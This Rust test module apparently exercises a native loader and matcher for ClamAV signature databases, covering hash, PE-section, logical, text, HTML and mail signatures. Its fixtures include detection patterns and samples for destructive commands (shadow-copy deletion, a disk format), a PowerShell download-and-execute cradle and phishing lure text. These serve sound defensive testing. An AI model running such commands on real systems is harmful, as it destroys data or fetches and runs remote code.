        let directory = tempfile::tempdir().unwrap();
        write(
            directory.path(),
            "main.ndb",
            "Win.Test.Family:0:*:deadbeef00112233\nUnsupported.Sig:11:*:11223344556677889900",
        );
        let mut index = NativeIndex::new();
        let stats = index
            .load_from_directory(directory.path(), LoadOptions::default())
            .unwrap();
        assert_eq!((stats.patterns, stats.patterns_skipped), (1, 1));
        assert_eq!(index.len(), 1);

        let sample = [0u8, 0, 0xde, 0xad, 0xbe, 0xef, 0x00, 0x11, 0x22, 0x33, 9];
        let digest = sha("ab");
        let matched = index
            .evaluate_patterns(&sample, sample.len() as u64, &digest, None)
            .matched
            .expect("pattern should match");
        assert_eq!(matched.threat_name, "Win.Test.Family");
        assert_eq!(matched.origin, MatchOrigin::Pattern);
        assert!(index
            .evaluate_patterns(&[0u8; 64], 64, &digest, None)
            .matched
            .is_none());

        // A file ClamAV vouches for is never convicted by a pattern.
        write(
            directory.path(),
            "daily.fp",
            &format!("{}:11:Allowed", "ab".repeat(16)),
        );
        let mut vouched = NativeIndex::new();
        vouched
            .load_from_directory(directory.path(), LoadOptions::default())
            .unwrap();
        assert!(vouched
            .evaluate_patterns(&sample, sample.len() as u64, &digest, Some(&md5("ab")))
            .matched
            .is_none());
    }

    #[test]
    fn logical_signatures_load_and_match_across_files() {
        let directory = tempfile::tempdir().unwrap();
        write(
            directory.path(),
            "daily.ldb",
            "Win.Test.Logical;Target:0;0&1;deadbeef00112233;cafebabe44556677\n\
             Win.Test.Regex;Target:0;0&1;deadbeef00112233;/evil.*regex/",
        );
        let mut index = NativeIndex::new();
        let stats = index
            .load_from_directory(directory.path(), LoadOptions::default())
            .unwrap();
        assert_eq!((stats.patterns, stats.patterns_skipped), (1, 1));

        let mut sample = vec![0x41u8; 8];
        sample.extend_from_slice(&[0xde, 0xad, 0xbe, 0xef, 0x00, 0x11, 0x22, 0x33]);
        sample.extend_from_slice(&[0x41; 8]);
        let digest = sha("ab");
        assert!(index
            .evaluate_patterns(&sample, sample.len() as u64, &digest, None)
            .matched
            .is_none());
        sample.extend_from_slice(&[0xca, 0xfe, 0xba, 0xbe, 0x44, 0x55, 0x66, 0x77]);
        let matched = index
            .evaluate_patterns(&sample, sample.len() as u64, &digest, None)
            .matched
            .expect("both pieces are present");
        assert_eq!(matched.threat_name, "Win.Test.Logical");
        assert_eq!(matched.origin, MatchOrigin::Pattern);
    }

    #[test]
    fn loads_whole_file_sha256_and_md5_databases() {
        let directory = tempfile::tempdir().unwrap();
        write(
            directory.path(),
            "daily.hsb",
            &format!("{}:4:Test.Sha", "11".repeat(32)),
        );
        write(
            directory.path(),
            "main.hdb",
            &format!("{}:4:Test.Md5", "22".repeat(16)),
        );

        let mut index = NativeIndex::new();
        let stats = index
            .load_from_directory(directory.path(), LoadOptions::default())
            .unwrap();
        assert_eq!(stats.file_hashes, 2);

        let matched = index
            .evaluate(&sha("11"), Some(&md5("ff")), Some(4), &[])
            .unwrap();
        assert_eq!(matched.threat_name, "Test.Sha");
        assert_eq!(matched.origin, MatchOrigin::WholeFile);

        let matched = index
            .evaluate(&sha("ff"), Some(&md5("22")), Some(4), &[])
            .unwrap();
        assert_eq!(matched.threat_name, "Test.Md5");
    }

    #[test]
    fn section_databases_put_the_size_before_the_hash() {
        let directory = tempfile::tempdir().unwrap();
        write(
            directory.path(),
            "daily.msb",
            &format!("512:{}:Test.Section", "33".repeat(32)),
        );
        write(
            directory.path(),
            "daily.mdb",
            &format!("256:{}:Test.SectionMd5", "44".repeat(16)),
        );

        let mut index = NativeIndex::new();
        let stats = index
            .load_from_directory(directory.path(), LoadOptions::default())
            .unwrap();
        assert_eq!(stats.section_hashes, 2);

        let sections = vec![SectionDigest {
            size: 512,
            md5: md5("00"),
            sha256: sha("33"),
        }];
        let matched = index
            .evaluate(&sha("ee"), Some(&md5("ee")), Some(9_999), &sections)
            .unwrap();
        assert_eq!(matched.threat_name, "Test.Section");
        assert_eq!(matched.origin, MatchOrigin::PeSection);

        let sections = vec![SectionDigest {
            size: 256,
            md5: md5("44"),
            sha256: sha("00"),
        }];
        assert_eq!(
            index
                .evaluate(&sha("ee"), Some(&md5("ee")), Some(9_999), &sections)
                .unwrap()
                .threat_name,
            "Test.SectionMd5"
        );
    }

    #[test]
    fn a_section_signature_does_not_fire_when_the_section_size_differs() {
        let directory = tempfile::tempdir().unwrap();
        write(
            directory.path(),
            "daily.msb",
            &format!("512:{}:Test.Section", "33".repeat(32)),
        );

        let mut index = NativeIndex::new();
        index
            .load_from_directory(directory.path(), LoadOptions::default())
            .unwrap();

        let sections = vec![SectionDigest {
            size: 4_096,
            md5: md5("00"),
            sha256: sha("33"),
        }];
        assert!(index
            .evaluate(&sha("ee"), Some(&md5("ee")), Some(9_999), &sections)
            .is_none());
    }

    #[test]
    fn allowlists_suppress_a_matching_signature() {
        let directory = tempfile::tempdir().unwrap();
        write(
            directory.path(),
            "daily.hsb",
            &format!("{}:4:Test.Sha", "11".repeat(32)),
        );
        write(
            directory.path(),
            "daily.sfp",
            &format!("{}:4:Vendor.Allowlisted", "11".repeat(32)),
        );

        let mut index = NativeIndex::new();
        let stats = index
            .load_from_directory(directory.path(), LoadOptions::default())
            .unwrap();
        assert_eq!(stats.allowlist_entries, 1);
        assert_eq!(index.allowlist_len(), 1);

        assert!(index
            .evaluate(&sha("11"), Some(&md5("ff")), Some(4), &[])
            .is_none());
        assert!(index.evaluate_sha256(&sha("11"), Some(4)).is_none());
    }

    #[test]
    fn an_md5_allowlist_entry_also_suppresses_a_sha256_signature() {
        let directory = tempfile::tempdir().unwrap();
        write(
            directory.path(),
            "daily.hsb",
            &format!("{}:4:Test.Sha", "11".repeat(32)),
        );
        write(
            directory.path(),
            "daily.fp",
            &format!("{}:4:Vendor.Allowlisted", "22".repeat(16)),
        );

        let mut index = NativeIndex::new();
        index
            .load_from_directory(directory.path(), LoadOptions::default())
            .unwrap();

        assert!(index
            .evaluate(&sha("11"), Some(&md5("22")), Some(4), &[])
            .is_none());
        assert!(index
            .evaluate(&sha("11"), Some(&md5("ff")), Some(4), &[])
            .is_some());
    }

    #[test]
    fn wildcard_sizes_match_any_subject() {
        let directory = tempfile::tempdir().unwrap();
        write(
            directory.path(),
            "daily.hsb",
            &format!("{}:*:Test.AnySize", "11".repeat(32)),
        );

        let mut index = NativeIndex::new();
        index
            .load_from_directory(directory.path(), LoadOptions::default())
            .unwrap();

        assert!(index
            .evaluate(&sha("11"), Some(&md5("ff")), Some(1), &[])
            .is_some());
        assert!(index
            .evaluate(&sha("11"), Some(&md5("ff")), None, &[])
            .is_some());
    }

    #[test]
    fn pua_databases_are_excluded_unless_requested() {
        let directory = tempfile::tempdir().unwrap();
        write(
            directory.path(),
            "daily.hsu",
            &format!("{}:4:Pua.Adware", "55".repeat(32)),
        );

        let mut index = NativeIndex::new();
        let stats = index
            .load_from_directory(directory.path(), LoadOptions::default())
            .unwrap();
        assert_eq!(stats.file_hashes, 0);

        let mut index = NativeIndex::new();
        let stats = index
            .load_from_directory(directory.path(), LoadOptions { include_pua: true })
            .unwrap();
        assert_eq!(stats.file_hashes, 1);
    }

    #[test]
    fn unrelated_and_malformed_lines_are_ignored() {
        let directory = tempfile::tempdir().unwrap();
        write(directory.path(), "daily.ldb", "logical;signature;body");
        write(directory.path(), "notes.txt", "irrelevant");
        let mut file = File::create(directory.path().join("daily.hsb")).unwrap();
        writeln!(file, "# a comment").unwrap();
        writeln!(file).unwrap();
        writeln!(file, "nothex:4:Bad.Hex").unwrap();
        writeln!(file, "{}:notanumber:Bad.Size", "11".repeat(32)).unwrap();
        writeln!(file, "{}:4:Missing.Nothing", "11".repeat(20)).unwrap();
        writeln!(file, "{}:4:Good.One", "11".repeat(32)).unwrap();

        let mut index = NativeIndex::new();
        let stats = index
            .load_from_directory(directory.path(), LoadOptions::default())
            .unwrap();
        assert_eq!(stats.file_hashes, 1);
        assert_eq!(
            index
                .evaluate(&sha("11"), Some(&md5("ff")), Some(4), &[])
                .unwrap()
                .threat_name,
            "Good.One"
        );
    }

    #[test]
    fn threat_names_containing_colons_are_preserved() {
        let directory = tempfile::tempdir().unwrap();
        write(
            directory.path(),
            "daily.hsb",
            &format!("{}:4:Win.Trojan:Agent-1", "11".repeat(32)),
        );

        let mut index = NativeIndex::new();
        index
            .load_from_directory(directory.path(), LoadOptions::default())
            .unwrap();
        assert_eq!(
            index
                .evaluate(&sha("11"), Some(&md5("ff")), Some(4), &[])
                .unwrap()
                .threat_name,
            "Win.Trojan:Agent-1"
        );
    }

    #[test]
    fn signatures_sharing_a_digest_but_pinning_different_sizes_both_resolve() {
        let directory = tempfile::tempdir().unwrap();
        let digest = "11".repeat(32);
        let mut file = File::create(directory.path().join("daily.hsb")).unwrap();
        writeln!(file, "{digest}:10:Test.Ten").unwrap();
        writeln!(file, "{digest}:20:Test.Twenty").unwrap();
        writeln!(file, "{digest}:30:Test.Thirty").unwrap();

        let mut index = NativeIndex::new();
        index
            .load_from_directory(directory.path(), LoadOptions::default())
            .unwrap();

        for (size, expected) in [(10, "Test.Ten"), (20, "Test.Twenty"), (30, "Test.Thirty")] {
            assert_eq!(
                index
                    .evaluate(&sha("11"), Some(&md5("ff")), Some(size), &[])
                    .unwrap()
                    .threat_name,
                expected
            );
        }
        assert!(index
            .evaluate(&sha("11"), Some(&md5("ff")), Some(40), &[])
            .is_none());
    }

    /// Builds a 64 bit PE with a single 0x1000 byte section starting at file offset 0x200.
    fn minimal_pe(section_body: u8) -> Vec<u8> {
        let mut bytes = vec![0u8; 0x1200];
        bytes[0..2].copy_from_slice(b"MZ");
        bytes[0x3c..0x40].copy_from_slice(&0x80u32.to_le_bytes());
        bytes[0x80..0x84].copy_from_slice(b"PE\0\0");

        let coff = 0x84;
        bytes[coff..coff + 2].copy_from_slice(&0x8664u16.to_le_bytes());
        bytes[coff + 2..coff + 4].copy_from_slice(&1u16.to_le_bytes());
        bytes[coff + 16..coff + 18].copy_from_slice(&0xf0u16.to_le_bytes());
        bytes[coff + 18..coff + 20].copy_from_slice(&0x0022u16.to_le_bytes());

        let optional = coff + 20;
        bytes[optional..optional + 2].copy_from_slice(&0x20bu16.to_le_bytes());
        bytes[optional + 16..optional + 20].copy_from_slice(&0x1000u32.to_le_bytes());
        bytes[optional + 24..optional + 32]
            .copy_from_slice(&0x0000_0001_4000_0000u64.to_le_bytes());
        bytes[optional + 32..optional + 36].copy_from_slice(&0x1000u32.to_le_bytes());
        bytes[optional + 36..optional + 40].copy_from_slice(&0x200u32.to_le_bytes());
        bytes[optional + 56..optional + 60].copy_from_slice(&0x2000u32.to_le_bytes());
        bytes[optional + 60..optional + 64].copy_from_slice(&0x200u32.to_le_bytes());
        bytes[optional + 68..optional + 70].copy_from_slice(&3u16.to_le_bytes());
        bytes[optional + 108..optional + 112].copy_from_slice(&16u32.to_le_bytes());

        let section = optional + 0xf0;
        bytes[section..section + 5].copy_from_slice(b".text");
        bytes[section + 8..section + 12].copy_from_slice(&0x1000u32.to_le_bytes());
        bytes[section + 12..section + 16].copy_from_slice(&0x1000u32.to_le_bytes());
        bytes[section + 16..section + 20].copy_from_slice(&0x1000u32.to_le_bytes());
        bytes[section + 20..section + 24].copy_from_slice(&0x200u32.to_le_bytes());
        bytes[section + 36..section + 40].copy_from_slice(&0x6000_0020u32.to_le_bytes());

        bytes[0x200..0x1200].fill(section_body);
        bytes
    }

    #[test]
    fn pe_section_digests_cover_each_section_body() {
        let digests = pe_section_digests(&minimal_pe(0xc3));
        assert_eq!(digests.len(), 1);
        assert_eq!(digests[0].size, 0x1000);
        assert_eq!(
            digests[0].sha256,
            Sha256::digest([0xc3u8; 0x1000]).as_slice()
        );
        assert_eq!(digests[0].md5, Md5::digest([0xc3u8; 0x1000]).as_slice());
    }

    #[test]
    fn only_sections_a_signature_could_match_are_hashed() {
        let sample = minimal_pe(0xc3);
        assert!(NativeIndex::new().section_digests(&sample).is_empty());

        let directory = tempfile::tempdir().unwrap();
        write(
            directory.path(),
            "daily.mdb",
            &format!("512:{}:Test.OtherSize", "44".repeat(16)),
        );
        let mut index = NativeIndex::new();
        index
            .load_from_directory(directory.path(), LoadOptions::default())
            .unwrap();
        assert!(index.section_digests(&sample).is_empty());

        write(
            directory.path(),
            "main.mdb",
            &format!("{}:{}:Test.ThisSize", 0x1000, "55".repeat(16)),
        );
        index
            .load_from_directory(directory.path(), LoadOptions::default())
            .unwrap();
        assert_eq!(index.section_digests(&sample), pe_section_digests(&sample));
    }

    #[test]
    fn a_repacked_variant_is_caught_by_its_section_hash() {
        let original = minimal_pe(0xc3);
        let section = pe_section_digests(&original).remove(0);

        // The section body is unchanged but the file as a whole is not, which is exactly the case
        // whole file hashing misses and section hashing is meant to catch.
        let mut repacked = original.clone();
        repacked.extend_from_slice(b"appended packer stub");
        assert_ne!(
            Sha256::digest(&original).as_slice(),
            Sha256::digest(&repacked).as_slice()
        );

        let directory = tempfile::tempdir().unwrap();
        write(
            directory.path(),
            "daily.msb",
            &format!(
                "{}:{}:Test.Repacked",
                section.size,
                hex::encode(section.sha256)
            ),
        );
        let mut index = NativeIndex::new();
        index
            .load_from_directory(directory.path(), LoadOptions::default())
            .unwrap();

        let matched = index
            .evaluate(
                &Sha256::digest(&repacked).into(),
                Some(&Md5::digest(&repacked).into()),
                Some(repacked.len() as u64),
                &index.section_digests(&repacked),
            )
            .unwrap();
        assert_eq!(matched.threat_name, "Test.Repacked");
        assert_eq!(matched.origin, MatchOrigin::PeSection);
    }

    #[test]
    fn md5_is_only_wanted_for_sizes_an_md5_entry_names() {
        let directory = tempfile::tempdir().unwrap();
        write(
            directory.path(),
            "main.hdb",
            &format!("{}:4096:Test.Md5", "22".repeat(16)),
        );
        write(
            directory.path(),
            "daily.hsb",
            &format!("{}:*:Test.Sha", "11".repeat(32)),
        );

        let mut index = NativeIndex::new();
        index
            .load_from_directory(directory.path(), LoadOptions::default())
            .unwrap();
        assert!(index.wants_file_md5(4096));
        // A SHA-256 wildcard does not make MD5 worth computing.
        assert!(!index.wants_file_md5(5 * 1024 * 1024 * 1024));

        write(
            directory.path(),
            "daily.fp",
            &format!("{}:*:Vendor.Clean", "33".repeat(16)),
        );
        let mut index = NativeIndex::new();
        index
            .load_from_directory(directory.path(), LoadOptions::default())
            .unwrap();
        assert!(index.wants_file_md5(5 * 1024 * 1024 * 1024));
    }

    #[test]
    fn a_missing_md5_still_allows_sha256_and_section_matches() {
        let directory = tempfile::tempdir().unwrap();
        write(
            directory.path(),
            "daily.hsb",
            &format!("{}:4:Test.Sha", "11".repeat(32)),
        );
        let mut index = NativeIndex::new();
        index
            .load_from_directory(directory.path(), LoadOptions::default())
            .unwrap();
        assert_eq!(
            index
                .evaluate(&sha("11"), None, Some(4), &[])
                .unwrap()
                .threat_name,
            "Test.Sha"
        );
    }

    #[test]
    fn pe_section_digests_are_empty_for_a_non_pe_sample() {
        assert!(pe_section_digests(b"not an executable at all").is_empty());
    }

    /// A database of signatures written against normalized text, and file type magic that makes
    /// mail and HTML something else.
    fn text_index() -> NativeIndex {
        let directory = tempfile::tempdir().unwrap();
        // "vssadmin delete shadows /all /quiet", and a logical one for "iex (new-object" and
        // "downloadstring(".
        write(
            directory.path(),
            "daily.ndb",
            &format!(
                "Win.Test.Shadows:7:*:{}\nWin.Test.AnyFile:0:*:{}",
                hex::encode("vssadmin delete shadows /all /quiet"),
                hex::encode("format c: /fs:ntfs /q /y")
            ),
        );
        write(
            directory.path(),
            "daily.ldb",
            &format!(
                "Win.Test.Cradle;Engine:51-255,Target:7;0&1;{};{}",
                hex::encode("iex (new-object net.webclient)"),
                hex::encode(".downloadstring('http")
            ),
        );
        write(
            directory.path(),
            "daily.ftm",
            "0:0:46726f6d3a20:Exim mail:CL_TYPE_ANY:CL_TYPE_MAIL\n\
             1:*:3c68746d6c3e:HTML data:CL_TYPE_ANY:CL_TYPE_HTML",
        );
        let mut index = NativeIndex::new();
        let stats = index
            .load_from_directory(directory.path(), LoadOptions::default())
            .unwrap();
        assert_eq!(stats.patterns, 3);
        index
    }

    fn matched(index: &NativeIndex, sample: &[u8]) -> Option<String> {
        index
            .evaluate_patterns(sample, sample.len() as u64, &sha("ab"), None)
            .matched
            .map(|found| found.threat_name)
    }

    #[test]
    fn text_signatures_match_text_as_clamav_normalizes_it() {
        let index = text_index();
        let script = b"@echo off\r\nVSSADMIN   Delete\tShadows /ALL /Quiet\r\nexit\r\n";
        assert_eq!(matched(&index, script).as_deref(), Some("Win.Test.Shadows"));
        // UTF-16 with a byte order mark reads as the ASCII it spells.
        let wide: Vec<u8> = [0xff, 0xfe]
            .into_iter()
            .chain(
                "IEX (New-Object Net.WebClient).DownloadString('http://x/y')"
                    .bytes()
                    .flat_map(|byte| [byte, 0]),
            )
            .collect();
        assert_eq!(matched(&index, &wide).as_deref(), Some("Win.Test.Cradle"));
        // A signature for any file is matched against the normalized text too.
        assert_eq!(
            matched(&index, b"FORMAT   C: /FS:NTFS /Q /Y\r\n").as_deref(),
            Some("Win.Test.AnyFile")
        );
        // The raw bytes of a file, text or not, never match a signature for normalized text.
        let mut program = b"MZ\x90\x00".to_vec();
        program.extend_from_slice(b"vssadmin delete shadows /all /quiet");
        assert_eq!(matched(&index, &program), None);
    }

    #[test]
    fn mail_html_and_partly_read_files_are_not_normalized_as_text() {
        let index = text_index();
        let line = b"vssadmin delete shadows /all /quiet\r\n";
        // Mail by its magic, HTML by its tags anywhere.
        assert_eq!(
            matched(&index, &[b"From: x\r\n".as_slice(), line].concat()),
            None
        );
        assert_eq!(
            matched(&index, &[line.as_slice(), b"<html>"].concat()),
            None
        );
        // Only the start of a larger file was read.
        let outcome = index.evaluate_patterns(line, 1 << 20, &sha("ab"), None);
        assert!(outcome.matched.is_none());
        // Text past what ClamAV normalizes.
        let mut big = line.to_vec();
        big.resize(
            super::super::textnorm::MAX_NORMALIZED_FILE as usize + 1,
            b' ',
        );
        assert_eq!(matched(&index, &big), None);
    }

    /// A database of signatures written against normalized HTML, with the magic that types a
    /// page.
    fn html_index() -> NativeIndex {
        let directory = tempfile::tempdir().unwrap();
        write(
            directory.path(),
            "daily.ndb",
            &format!(
                "Html.Test.PhishLink:3:*:{}
Html.Test.Words:3:*:{}",
                hex::encode("http://login-verify.example.test/secure"),
                hex::encode("your account will be suspended")
            ),
        );
        write(
            directory.path(),
            "daily.ftm",
            "1:*:3c68746d6c3e:HTML data:CL_TYPE_ANY:CL_TYPE_HTML
             1:*:3c6120*(68|48)(72|52)6566:HTML data:CL_TYPE_ANY:CL_TYPE_HTML",
        );
        let mut index = NativeIndex::new();
        let stats = index
            .load_from_directory(directory.path(), LoadOptions::default())
            .unwrap();
        assert_eq!(stats.patterns, 2);
        index
    }

    #[test]
    fn html_signatures_match_pages_as_clamav_normalizes_them() {
        let index = html_index();
        // The link, written in capitals and quoted with apostrophes, as a page would.
        let page = b"<html><body><!-- tracking -->
<A HREF='HTTP://Login-Verify.Example.TEST/secure?id=1'>                     Sign in</A></body></html>";
        assert_eq!(
            matched(&index, page).as_deref(),
            Some("Html.Test.PhishLink")
        );
        // Words split over lines, with a character reference in them.
        let warning = b"<html>Your  account
 will be&#32;SUSPENDED today</html>";
        assert_eq!(matched(&index, warning).as_deref(), Some("Html.Test.Words"));
        // The same bytes in a file that is no page, or as a page's raw bytes only: nothing.
        let plain = b"http://login-verify.example.test/secure is in this text file";
        assert_eq!(matched(&index, plain), None);
        let commented = b"<html><!-- your account will be suspended --></html>";
        assert_eq!(matched(&index, commented), None);
    }

    #[test]
    fn mail_signatures_match_only_files_typed_as_mail() {
        let directory = tempfile::tempdir().unwrap();
        write(
            directory.path(),
            "daily.ndb",
            &format!(
                "Email.Test.Lure:4:*:{}",
                hex::encode("please verify your mailbox quota now")
            ),
        );
        write(
            directory.path(),
            "daily.ftm",
            "0:0:46726f6d3a20:Exim mail:CL_TYPE_ANY:CL_TYPE_MAIL
             0:0:52656365697665643a20:Raw mail:CL_TYPE_ANY:CL_TYPE_MAIL",
        );
        let mut index = NativeIndex::new();
        index
            .load_from_directory(directory.path(), LoadOptions::default())
            .unwrap();
        let lure = "please verify your mailbox quota now";
        let message = format!(
            "Received: from x
From: it@example.test

{lure}
"
        );
        assert_eq!(
            matched(&index, message.as_bytes()).as_deref(),
            Some("Email.Test.Lure")
        );
        // The same words in a file that is no message.
        let note = format!(
            "notes
{lure}
"
        );
        assert_eq!(matched(&index, note.as_bytes()), None);
    }
}
